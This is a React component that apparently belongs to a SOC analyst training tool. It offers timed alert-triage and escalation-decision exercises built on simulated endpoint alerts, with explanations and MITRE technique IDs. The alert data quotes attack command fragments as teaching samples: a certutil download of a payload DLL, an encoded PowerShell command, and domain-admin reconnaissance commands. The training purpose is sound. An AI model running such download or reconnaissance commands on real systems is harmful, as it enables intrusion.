// Interactive Practise Exercises for LDPIE Progression
// Provides hands-on triage, TP/FP classification, escalation, and noise analysis

import { useState, useEffect, useCallback, useMemo } from "react";
import { cn } from "@/lib/utils";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import {
  Clock, AlertTriangle, CheckCircle2, XCircle, ArrowUpRight,
  Shield, Activity, Timer, Target, RotateCcw, ChevronRight,
  Zap, HelpCircle, Volume2, VolumeX
} from "lucide-react";

// ── Exercise Data ────────────────────────────────────────────────────────────

interface TriageAlert {
  id: string;
  process: string;
  parentProcess: string;
  hostname: string;
  user: string;
  description: string;
  severity: "critical" | "high" | "medium" | "low";
  classification: "true_positive" | "false_positive";
  explanation: string;
  mitre?: string;
  type: "process" | "service" | "application";
}

const TRIAGE_ALERTS: TriageAlert[] = [
  {
    id: "PRC-001",
    process: "powershell.exe",
    parentProcess: "winword.exe",
    hostname: "FIN-WS-03",
    user: "r.gupta",
    description: "PowerShell spawned from Word with encoded command: -enc VwByAGkAdABlAC0...",
    severity: "critical",
    classification: "true_positive",
    explanation: "Word does not legitimately spawn PowerShell. This is a classic macro-based attack — the encoded command hides malicious intent. Parent-child relationship (winword.exe → powershell.exe) is a confirmed indicator of document-based initial access (T1059.001).",
    mitre: "T1059.001",
    type: "process",
  },
  {
    id: "PRC-002",
    process: "svchost.exe",
    parentProcess: "services.exe",
    hostname: "DC-PRIMARY",
    user: "SYSTEM",
    description: "svchost.exe spawned by services.exe with flag -k netsvcs, running from System32",
    severity: "low",
    classification: "false_positive",
    explanation: "This is completely normal. svchost.exe is a Windows system process that hosts services — it should be spawned by services.exe, run from System32, and operate as SYSTEM. The -k netsvcs flag is a standard service group. No investigation needed.",
    type: "service",
  },
  {
    id: "PRC-003",
    process: "chrome.exe",
    parentProcess: "explorer.exe",
    hostname: "MKT-WS-01",
    user: "k.reed",
    description: "chrome.exe making high-volume outbound connections to 45.33.32.0/24 (Shodan IP range)",
    severity: "medium",
    classification: "true_positive",
    explanation: "While Chrome spawning from explorer.exe is normal, high-volume connections to a Shodan IP range is suspicious. This could indicate a browser extension exfiltrating data, or the user unknowingly visiting a compromised site that performs port scanning via WebRTC. Investigate browser extensions and recent browsing history.",
    mitre: "T1071.001",
    type: "application",
  },
  {
    id: "PRC-004",
    process: "notepad.exe",
    parentProcess: "cmd.exe",
    hostname: "DEV-WS-02",
    user: "h.zhang",
    description: "notepad.exe opened from cmd.exe to edit config file at C:\\Projects\\api\\config.json",
    severity: "low",
    classification: "false_positive",
    explanation: "Developer opening a config file via command line is routine activity. The parent (cmd.exe) and target (config.json in a Projects folder) indicate normal development workflow. No suspicious indicators — process location, user context, and file target are all expected for a developer workstation.",
    type: "application",
  },
  {
    id: "PRC-005",
    process: "svchost_update.exe",
    parentProcess: "explorer.exe",
    hostname: "HR-LAP-01",
    user: "m.patel",
    description: "svchost_update.exe running from AppData\\Local\\Temp with 78% CPU, encrypting files across mapped drives",
    severity: "critical",
    classification: "true_positive",
    explanation: "CRITICAL — Ransomware confirmed. Three red flags: (1) svchost_update.exe is masquerading as a system service — real svchost never has '_update' suffix and never runs from Temp folders, (2) spawned by explorer.exe not services.exe, (3) mass file encryption activity across network drives indicates active ransomware. Immediate isolation required.",
    mitre: "T1486",
    type: "service",
  },
  {
    id: "PRC-006",
    process: "wscript.exe",
    parentProcess: "outlook.exe",
    hostname: "SALES-LAP-01",
    user: "b.novak",
    description: "wscript.exe launched from Outlook executing .vbs script from Downloads folder",
    severity: "high",
    classification: "true_positive",
    explanation: "Outlook spawning Windows Script Host (wscript.exe) to execute a VBS file from Downloads is a classic phishing payload execution chain. The user likely opened a malicious email attachment. This is T1059.005 (Visual Basic scripting) — investigate the email source, quarantine the script, and check for persistence mechanisms.",
    mitre: "T1059.005",
    type: "application",
  },
  {
    id: "PRC-007",
    process: "MsMpEng.exe",
    parentProcess: "services.exe",
    hostname: "LEGAL-WS-01",
    user: "SYSTEM",
    description: "MsMpEng.exe (Windows Defender) high CPU usage during scheduled scan at 02:00",
    severity: "low",
    classification: "false_positive",
    explanation: "MsMpEng.exe is the Microsoft Defender antimalware service. High CPU during scheduled scan times is expected behavior. Running as SYSTEM, spawned by services.exe — all normal. The timestamp (02:00) aligns with typical scheduled scan windows set by Group Policy.",
    type: "service",
  },
  {
    id: "PRC-008",
    process: "certutil.exe",
    parentProcess: "powershell.exe",
    hostname: "IT-WS-01",
    user: "admin.jones",
    description: "certutil.exe -urlcache -split -f http://10.0.1.50/payload.dll downloading file from internal server",
    severity: "high",
    classification: "true_positive",
    explanation: "certutil.exe is a legitimate Windows utility but frequently abused for downloading malicious payloads (LOLBin — Living off the Land Binary). The -urlcache -split -f flags are a known download technique (T1105). Even though the source is internal, downloading a .dll payload is highly suspicious. Verify with admin.jones if this is an authorized IT action with a change ticket.",
    mitre: "T1105",
    type: "process",
  },
];

// Pick 5 random alerts for each exercise session
function pickAlerts(count: number): TriageAlert[] {
  const shuffled = [...TRIAGE_ALERTS].sort(() => Math.random() - 0.5);
  return shuffled.slice(0, count);
}

// ── SLA Timer Hook ───────────────────────────────────────────────────────────

function useSLATimer(durationSeconds: number, isActive: boolean) {
  const [elapsed, setElapsed] = useState(0);

  useEffect(() => {
    if (!isActive) return;
    const interval = setInterval(() => setElapsed(prev => prev + 1), 1000);
    return () => clearInterval(interval);
  }, [isActive]);

  const remaining = Math.max(0, durationSeconds - elapsed);
  const isBreached = elapsed >= durationSeconds;
  const progress = Math.min(100, (elapsed / durationSeconds) * 100);

  return { elapsed, remaining, isBreached, progress, reset: () => setElapsed(0) };
}

// ── Exercise 1: Triage 5 Alerts Under SLA ────────────────────────────────────

function TriageExercise() {
  const [alerts] = useState(() => pickAlerts(5));
  const [currentIndex, setCurrentIndex] = useState(0);
  const [decisions, setDecisions] = useState<Record<string, "true_positive" | "false_positive" | null>>({});
  const [showResult, setShowResult] = useState(false);
  const [exerciseComplete, setExerciseComplete] = useState(false);
  const sla = useSLATimer(180, !exerciseComplete); // 3 min SLA

  const current = alerts[currentIndex];
  const decision = current ? decisions[current.id] : null;

  const makeDecision = (classification: "true_positive" | "false_positive") => {
    if (!current) return;
    setDecisions(prev => ({ ...prev, [current.id]: classification }));
    setShowResult(true);
  };

  const nextAlert = () => {
    setShowResult(false);
    if (currentIndex < alerts.length - 1) {
      setCurrentIndex(prev => prev + 1);
    } else {
      setExerciseComplete(true);
    }
  };

  const score = useMemo(() => {
    let correct = 0;
    alerts.forEach(a => { if (decisions[a.id] === a.classification) correct++; });
    return correct;
  }, [alerts, decisions]);

  const typeLabel: Record<string, string> = { process: "Process", service: "Service", application: "Application" };
  const severityColor: Record<string, string> = {
    critical: "bg-destructive/20 text-destructive border-destructive/30",
    high: "bg-orange-500/20 text-orange-400 border-orange-500/30",
    medium: "bg-warning/20 text-warning border-warning/30",
    low: "bg-success/20 text-success border-success/30",
  };

  if (exerciseComplete) {
    return (
      <div className="rounded-xl border border-border/30 bg-card p-4 space-y-3">
        <div className="flex items-center justify-between">
          <h4 className="font-display font-bold text-sm flex items-center gap-2">
            <CheckCircle2 className="w-4 h-4 text-success" /> Triage Complete
          </h4>
          <div className="flex items-center gap-2">
            <Badge variant="outline" className={cn("text-xs", sla.isBreached ? "border-destructive/30 text-destructive" : "border-success/30 text-success")}>
              {sla.isBreached ? "SLA BREACHED" : "Within SLA"}
            </Badge>
            <span className="text-xs text-muted-foreground">{Math.floor(sla.elapsed / 60)}m {sla.elapsed % 60}s</span>
          </div>
        </div>
        <div className="grid grid-cols-3 gap-3 text-center">
          <div className="bg-secondary/20 rounded-lg p-2 border border-border/20">
            <div className="text-xl font-display font-bold text-foreground">{score}/{alerts.length}</div>
            <div className="text-[10px] text-muted-foreground">Correct</div>
          </div>
          <div className="bg-secondary/20 rounded-lg p-2 border border-border/20">
            <div className={cn("text-xl font-display font-bold", score >= 4 ? "text-success" : score >= 3 ? "text-warning" : "text-destructive")}>
              {score >= 4 ? "Strong" : score >= 3 ? "Developing" : "Needs Practice"}
            </div>
            <div className="text-[10px] text-muted-foreground">Assessment</div>
          </div>
          <div className="bg-secondary/20 rounded-lg p-2 border border-border/20">
            <div className="text-xl font-display font-bold text-foreground">{Math.round(sla.elapsed / alerts.length)}s</div>
            <div className="text-[10px] text-muted-foreground">Avg per alert</div>
          </div>
        </div>
        {/* Review */}
        <div className="space-y-1.5 mt-2">
          {alerts.map(a => {
            const isCorrect = decisions[a.id] === a.classification;
            return (
              <div key={a.id} className={cn("rounded-lg border p-2 text-[10px]", isCorrect ? "border-success/20 bg-success/5" : "border-destructive/20 bg-destructive/5")}>
                <div className="flex items-center gap-2">
                  {isCorrect ? <CheckCircle2 className="w-3 h-3 text-success" /> : <XCircle className="w-3 h-3 text-destructive" />}
                  <span className="font-medium">{a.process}</span>
                  <span className="text-muted-foreground">← {a.parentProcess}</span>
                  <Badge variant="outline" className="text-[8px] ml-auto">{a.classification === "true_positive" ? "TP" : "FP"}</Badge>
                </div>
                {!isCorrect && <div className="mt-1 text-muted-foreground pl-5">{a.explanation}</div>}
              </div>
            );
          })}
        </div>
      </div>
    );
  }

  if (!current) return null;

  return (
    <div className="rounded-xl border border-border/30 bg-card overflow-hidden">
      {/* SLA Timer Bar */}
      <div className="px-3 py-2 bg-secondary/10 border-b border-border/30 flex items-center justify-between">
        <div className="flex items-center gap-2">
          <Timer className={cn("w-4 h-4", sla.isBreached ? "text-destructive animate-pulse" : sla.remaining < 60 ? "text-warning" : "text-success")} />
          <span className="text-xs font-mono">{Math.floor(sla.remaining / 60)}:{String(sla.remaining % 60).padStart(2, "0")}</span>
          <span className="text-[10px] text-muted-foreground">SLA: 3 min</span>
        </div>
        <div className="flex items-center gap-2">
          <span className="text-[10px] text-muted-foreground">Alert {currentIndex + 1}/{alerts.length}</span>
          <div className="flex gap-0.5">
            {alerts.map((_, i) => (
              <div key={i} className={cn("w-2 h-2 rounded-full",
                i < currentIndex ? (decisions[alerts[i].id] === alerts[i].classification ? "bg-success" : "bg-destructive")
                : i === currentIndex ? "bg-primary" : "bg-secondary/50"
              )} />
            ))}
          </div>
        </div>
      </div>
      {/* SLA Progress Bar */}
      <div className="h-0.5 bg-secondary/30">
        <div className={cn("h-full transition-all duration-1000", sla.isBreached ? "bg-destructive" : sla.progress > 70 ? "bg-warning" : "bg-success")} style={{ width: `${sla.progress}%` }} />
      </div>

      {/* Alert Card */}
      <div className="p-3 space-y-3">
        <div className="flex items-center gap-2 flex-wrap">
          <Badge variant="outline" className={cn("text-[9px]", severityColor[current.severity])}>{current.severity.toUpperCase()}</Badge>
          <Badge variant="outline" className="text-[9px] border-primary/30 text-primary">{typeLabel[current.type]}</Badge>
          <span className="text-[10px] font-mono text-muted-foreground">{current.id}</span>
          {current.mitre && <Badge variant="outline" className="text-[9px] border-primary/30 text-primary">{current.mitre}</Badge>}
        </div>

        <div className="bg-background/50 rounded-lg p-3 border border-border/20 font-mono text-xs space-y-1.5">
          <div className="flex items-center gap-2">
            <Activity className="w-3.5 h-3.5 text-primary flex-shrink-0" />
            <span className="text-muted-foreground">Process:</span>
            <span className="text-foreground font-semibold">{current.process}</span>
          </div>
          <div className="flex items-center gap-2 pl-5">
            <span className="text-muted-foreground">Parent:</span>
            <span className="text-foreground">{current.parentProcess}</span>
          </div>
          <div className="flex items-center gap-2 pl-5">
            <span className="text-muted-foreground">Host:</span>
            <span className="text-foreground">{current.hostname}</span>
            <span className="text-muted-foreground ml-2">User:</span>
            <span className="text-foreground">{current.user}</span>
          </div>
          <div className="mt-1.5 pt-1.5 border-t border-border/20 text-muted-foreground">
            {current.description}
          </div>
        </div>

        {!showResult ? (
          <div className="grid grid-cols-2 gap-2">
            <Button
              variant="outline"
              className="border-destructive/30 text-destructive hover:bg-destructive/10 h-auto py-2.5"
              onClick={() => makeDecision("true_positive")}
            >
              <AlertTriangle className="w-4 h-4 mr-2" />
              <div className="text-left">
                <div className="text-xs font-semibold">True Positive</div>
                <div className="text-[9px] opacity-70">Real threat — investigate</div>
              </div>
            </Button>
            <Button
              variant="outline"
              className="border-success/30 text-success hover:bg-success/10 h-auto py-2.5"
              onClick={() => makeDecision("false_positive")}
            >
              <Shield className="w-4 h-4 mr-2" />
              <div className="text-left">
                <div className="text-xs font-semibold">False Positive</div>
                <div className="text-[9px] opacity-70">Benign activity</div>
              </div>
            </Button>
          </div>
        ) : (
          <div className={cn(
            "rounded-lg border p-3 space-y-2",
            decision === current.classification ? "border-success/30 bg-success/5" : "border-destructive/30 bg-destructive/5"
          )}>
            <div className="flex items-center gap-2">
              {decision === current.classification
                ? <CheckCircle2 className="w-4 h-4 text-success" />
                : <XCircle className="w-4 h-4 text-destructive" />
              }
              <span className="text-xs font-semibold">
                {decision === current.classification ? "Correct" : `Incorrect — This is a ${current.classification === "true_positive" ? "True Positive" : "False Positive"}`}
              </span>
            </div>
            <p className="text-[10px] text-muted-foreground leading-relaxed">{current.explanation}</p>
            <Button size="sm" className="text-[10px] h-7 mt-1" onClick={nextAlert}>
              {currentIndex < alerts.length - 1 ? "Next Alert" : "View Results"}
              <ChevronRight className="w-3 h-3 ml-1" />
            </Button>
          </div>
        )}
      </div>
    </div>
  );
}

// ── Exercise 2: Escalation Decision ──────────────────────────────────────────

interface EscalationScenario {
  title: string;
  chain: { process: string; action: string; indicator: "normal" | "suspicious" | "malicious" }[];
  context: string;
  shouldEscalate: boolean;
  reasoning: string;
  conflictingSignal?: string;
}

const ESCALATION_SCENARIOS: EscalationScenario[] = [
  {
    title: "Confirmed Malicious Execution Chain on Finance Workstation",
    chain: [
      { process: "outlook.exe", action: "Received email with .xlsm attachment", indicator: "normal" },
      { process: "excel.exe", action: "Opened salary_review_2026.xlsm — macro enabled", indicator: "suspicious" },
      { process: "powershell.exe", action: "Spawned with -enc flag, downloading payload from 185.220.101.45", indicator: "malicious" },
      { process: "rundll32.exe", action: "Loading downloaded DLL from %TEMP%\\update.dll", indicator: "malicious" },
      { process: "cmd.exe", action: "whoami /all && net group 'Domain Admins' /domain", indicator: "malicious" },
    ],
    context: "FIN-WS-01 (john.doe) — Finance department workstation with access to SAP and banking portals. EDR agent v7.2.1 is current. No scheduled IT maintenance or approved change tickets for this endpoint.",
    shouldEscalate: true,
    reasoning: "This is a confirmed attack chain: phishing email → macro execution → PowerShell payload download → DLL sideloading → Active Directory reconnaissance. The endpoint has access to financial systems. Immediate escalation to L2/L3 is required. Containment actions: isolate endpoint, block external IP at perimeter, preserve memory dump for forensics. CERT-In 6-hour reporting threshold may apply if financial data is compromised.",
  },
  {
    title: "Suspicious but Potentially Legitimate IT Activity",
    chain: [
      { process: "cmd.exe", action: "Launched by admin.jones via RDP session", indicator: "normal" },
      { process: "powershell.exe", action: "Running SCCM deployment script from \\\\IT-SHARE\\scripts\\", indicator: "normal" },
      { process: "certutil.exe", action: "Downloading agent update from internal server 10.0.1.50", indicator: "suspicious" },
      { process: "msiexec.exe", action: "Installing edr-agent-7.2.1.msi silently", indicator: "normal" },
    ],
    context: "IT-WS-01 (admin.jones) — IT administrator workstation. Change ticket CHG-2026-0215 approved for EDR agent fleet update. Maintenance window: 06:00-10:00.",
    shouldEscalate: false,
    reasoning: "Despite certutil.exe usage (a known LOLBin), this activity aligns with an approved change ticket. The admin account, internal source server, and MSI installation pattern are consistent with legitimate IT operations. Document the observation, note the change ticket correlation, and close as false positive. However, log the certutil usage for baseline — if seen outside maintenance windows, it becomes suspicious.",
    conflictingSignal: "certutil.exe is flagged as a LOLBin by threat intel, but the context (approved change ticket, admin account, internal source) indicates legitimate use.",
  },
  {
    title: "Ambiguous Signal — Noise or Reconnaissance?",
    chain: [
      { process: "explorer.exe", action: "User browsing mapped network drives", indicator: "normal" },
      { process: "explorer.exe", action: "Accessing \\\\FILE-SRV\\HR-Confidential unexpectedly", indicator: "suspicious" },
      { process: "explorer.exe", action: "Opening 5 folders in 12 seconds across different shares", indicator: "suspicious" },
      { process: "explorer.exe", action: "Copying employee_records.xlsx to USB drive E:\\", indicator: "malicious" },
    ],
    context: "OPS-WS-01 (r.brown) — Operations staff, typically accesses \\\\FILE-SRV\\Operations only. No documented need for HR data access. USB policy: restricted but not blocked for Operations dept.",
    shouldEscalate: true,
    reasoning: "While individual actions seem benign, the pattern reveals insider threat indicators: (1) accessing HR-Confidential outside normal scope, (2) rapid browsing across multiple shares (reconnaissance), (3) exfiltrating sensitive data to USB. This is T1052.001 (Exfiltration over Physical Medium). Escalate to L2 and notify HR/Legal. Do NOT alert the user — insider investigations require careful handling to preserve evidence and prevent destruction.",
    conflictingSignal: "The process (explorer.exe) is completely legitimate, and USB access is technically allowed for this department. The threat is in the PATTERN, not the tools.",
  },
];

function EscalationExercise() {
  const [scenarioIdx, setScenarioIdx] = useState(0);
  const [decision, setDecision] = useState<boolean | null>(null);
  const [showResult, setShowResult] = useState(false);
  const [completed, setCompleted] = useState<boolean[]>([]);

  const scenario = ESCALATION_SCENARIOS[scenarioIdx];
  const indicatorColor = { normal: "border-success/30 bg-success/5", suspicious: "border-warning/30 bg-warning/5", malicious: "border-destructive/30 bg-destructive/5" };
  const indicatorBadge = { normal: "border-success/30 text-success", suspicious: "border-warning/30 text-warning", malicious: "border-destructive/30 text-destructive" };

  const handleDecision = (shouldEscalate: boolean) => {
    setDecision(shouldEscalate);
    setShowResult(true);
  };

  const next = () => {
    setCompleted(prev => [...prev, decision === scenario.shouldEscalate]);
    setDecision(null);
    setShowResult(false);
    if (scenarioIdx < ESCALATION_SCENARIOS.length - 1) {
      setScenarioIdx(prev => prev + 1);
    }
  };

  return (
    <div className="rounded-xl border border-border/30 bg-card overflow-hidden">
      <div className="px-3 py-2 bg-secondary/10 border-b border-border/30 flex items-center justify-between">
        <div className="flex items-center gap-2">
          <ArrowUpRight className="w-4 h-4 text-primary" />
          <span className="text-xs font-semibold">Escalation Decision</span>
        </div>
        <span className="text-[10px] text-muted-foreground">Scenario {scenarioIdx + 1}/{ESCALATION_SCENARIOS.length}</span>
      </div>

      <div className="p-3 space-y-3">
        <h4 className="font-display font-bold text-sm">{scenario.title}</h4>

        {/* Execution Chain */}
        <div className="space-y-1">
          {scenario.chain.map((step, i) => (
            <div key={i} className={cn("rounded-lg border p-2 flex items-start gap-2", indicatorColor[step.indicator])}>
              <div className="w-5 h-5 rounded-full bg-background/50 flex items-center justify-center text-[9px] font-bold shrink-0 mt-0.5">{i + 1}</div>
              <div className="flex-1 min-w-0">
                <div className="flex items-center gap-2">
                  <span className="text-[11px] font-mono font-semibold">{step.process}</span>
                  <Badge variant="outline" className={cn("text-[8px]", indicatorBadge[step.indicator])}>{step.indicator.toUpperCase()}</Badge>
                </div>
                <div className="text-[10px] text-muted-foreground">{step.action}</div>
              </div>
            </div>
          ))}
        </div>

        {/* Context */}
        <div className="bg-background/50 rounded-lg p-2.5 border border-border/20 text-[10px] text-muted-foreground">
          <div className="font-semibold text-foreground mb-0.5 text-[11px]">Operational Context</div>
          {scenario.context}
        </div>

        {/* Conflicting Signal */}
        {scenario.conflictingSignal && (
          <div className="bg-warning/5 border border-warning/20 rounded-lg p-2.5 text-[10px]">
            <div className="flex items-center gap-1.5 mb-1">
              <HelpCircle className="w-3.5 h-3.5 text-warning" />
              <span className="font-semibold text-warning text-[11px]">Conflicting Signal</span>
            </div>
            <div className="text-muted-foreground">{scenario.conflictingSignal}</div>
          </div>
        )}

        {!showResult ? (
          <div className="grid grid-cols-2 gap-2">
            <Button
              variant="outline"
              className="border-destructive/30 text-destructive hover:bg-destructive/10 h-auto py-2.5"
              onClick={() => handleDecision(true)}
            >
              <ArrowUpRight className="w-4 h-4 mr-2" />
              <div className="text-left">
                <div className="text-xs font-semibold">Escalate to L2/L3</div>
                <div className="text-[9px] opacity-70">Confirmed threat</div>
              </div>
            </Button>
            <Button
              variant="outline"
              className="border-success/30 text-success hover:bg-success/10 h-auto py-2.5"
              onClick={() => handleDecision(false)}
            >
              <Shield className="w-4 h-4 mr-2" />
              <div className="text-left">
                <div className="text-xs font-semibold">Handle at L1</div>
                <div className="text-[9px] opacity-70">Document &amp; close</div>
              </div>
            </Button>
          </div>
        ) : (
          <div className={cn(
            "rounded-lg border p-3 space-y-2",
            decision === scenario.shouldEscalate ? "border-success/30 bg-success/5" : "border-destructive/30 bg-destructive/5"
          )}>
            <div className="flex items-center gap-2">
              {decision === scenario.shouldEscalate
                ? <CheckCircle2 className="w-4 h-4 text-success" />
                : <XCircle className="w-4 h-4 text-destructive" />
              }
              <span className="text-xs font-semibold">
                {decision === scenario.shouldEscalate ? "Correct Decision" : `Incorrect — ${scenario.shouldEscalate ? "This should be escalated" : "This can be handled at L1"}`}
              </span>
            </div>
            <p className="text-[10px] text-muted-foreground leading-relaxed">{scenario.reasoning}</p>
            {scenarioIdx < ESCALATION_SCENARIOS.length - 1 && (
              <Button size="sm" className="text-[10px] h-7 mt-1" onClick={next}>
                Next Scenario <ChevronRight className="w-3 h-3 ml-1" />
              </Button>
            )}
          </div>
        )}
      </div>
    </div>
  );
}

// ── Main Practise Exercises Component ────────────────────────────────────────

interface PractiseExercisesProps {
  topic: string;
  className?: string;
}

export function PractiseExercises({ topic, className }: PractiseExercisesProps) {
  const [activeExercise, setActiveExercise] = useState(0);
  const [key, setKey] = useState(0); // force remount for reset

  const isProcessTopic = topic.toLowerCase().includes("process") || topic.toLowerCase().includes("service") || topic.toLowerCase().includes("application");

  if (!isProcessTopic) return null;

  const exercises = [
    { label: "SLA Triage (5 Alerts)", icon: Timer, description: "Classify 5 process/service/app alerts as TP or FP under SLA pressure" },
    { label: "Escalation Decisions", icon: ArrowUpRight, description: "Analyze execution chains and decide: escalate or handle at L1?" },
  ];

  return (
    <div className={cn("space-y-3 mt-3", className)}>
      <div className="flex items-center justify-between">
        <div className="flex items-center gap-2">
          <Zap className="w-4 h-4 text-warning" />
          <span className="text-xs font-semibold text-foreground">Interactive Exercises</span>
        </div>
        <Button
          variant="ghost"
          size="sm"
          className="text-[10px] h-6 text-muted-foreground"
          onClick={() => setKey(prev => prev + 1)}
        >
          <RotateCcw className="w-3 h-3 mr-1" /> Reset
        </Button>
      </div>

      {/* Exercise Selector */}
      <div className="flex gap-1.5">
        {exercises.map((ex, i) => {
          const Icon = ex.icon;
          return (
            <button
              key={i}
              onClick={() => setActiveExercise(i)}
              className={cn(
                "flex items-center gap-1.5 px-3 py-1.5 rounded-lg border text-xs font-medium transition-all",
                activeExercise === i
                  ? "bg-warning/10 border-warning/30 text-warning ring-1 ring-warning/20"
                  : "bg-secondary/30 border-border/50 text-muted-foreground hover:bg-secondary/50"
              )}
            >
              <Icon className="w-3.5 h-3.5" />
              {ex.label}
            </button>
          );
        })}
      </div>

      <p className="text-[10px] text-muted-foreground">{exercises[activeExercise].description}</p>

      {/* Active Exercise */}
      <div key={key}>
        {activeExercise === 0 && <TriageExercise />}
        {activeExercise === 1 && <EscalationExercise />}
      </div>
    </div>
  );
}
